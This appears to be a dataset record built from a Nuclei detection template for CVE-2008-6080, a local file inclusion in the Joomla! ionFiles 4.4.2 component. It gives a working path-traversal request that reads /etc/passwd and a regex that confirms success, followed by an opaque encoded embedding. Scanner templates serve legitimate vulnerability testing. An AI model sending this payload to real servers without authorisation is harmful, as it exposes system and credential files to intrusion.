# Slot: 7dd5bdb359c77ccb
## Domain
security/nuclei/medium

## Invariant
Joomla! ionFiles 4.4.2 - Local File Inclusion

## Context
tags: cve, cve2008, edb, joomla, lfi, codecall, vuln
cwe: CWE-22
provenance: nuclei-templates/http/cves/2008/CVE-2008-6080.yaml

## Actions
- mimic:http_request method=GET paths=['{{BaseURL}}/components/com_ionfiles/download.php?file=../../../../../../../../etc/passwd&download=1']

## Gate
- regex part=body values=['root:.*:0:0:'] cond=or
- status part=body values=[200] cond=or

## Embedding
7eb7/yjv+vz6+RL9/wIRAfUK8fsLAiD0+Az/8gDKCgAAAQoC8PX3/Prw9//m8QUADw0V5/MMAvEOD/ESAhHFFv4L8/rz/+sICSYUDAv/8fbz8/f/BxADGQv58/EbAegHB/71f/AF9PkMEv36Df8I+gPg/fMJ+gIICvsZAQ4IBQsTFPcVAP/1//b7E/f9/ev9+wvrCfjr/BfsHAQDC//vCQLr+Dzv5+4KD/0CDgvzBQj4F/wL9/r7GvXw9fMCEOb//fgT+f/y/esiEAce6vj79vz5+AsJ/9oD7RYfCu/86pT/9/r24QsD6v4OBPXm8wMg+fIRBPPmDhEKLgsG6RAnDeb/7vUhDxcGAAXnBfkNARPn/gr0DSvu+AAA/Q0EAPgUAQ79HPr4G/34+RPv/AkCBwEJ9foU+/kN/AH3+P0T9ab/IQLoAwbk8Qz4Bvf2AhEICSHuAwdCCOkR+gP+Av4SDg0G/Qf5APL3COX7+ej++wztBQQB/Q4OB+P/+hT+BAry

## Metadata
- source: marked
- severity: medium
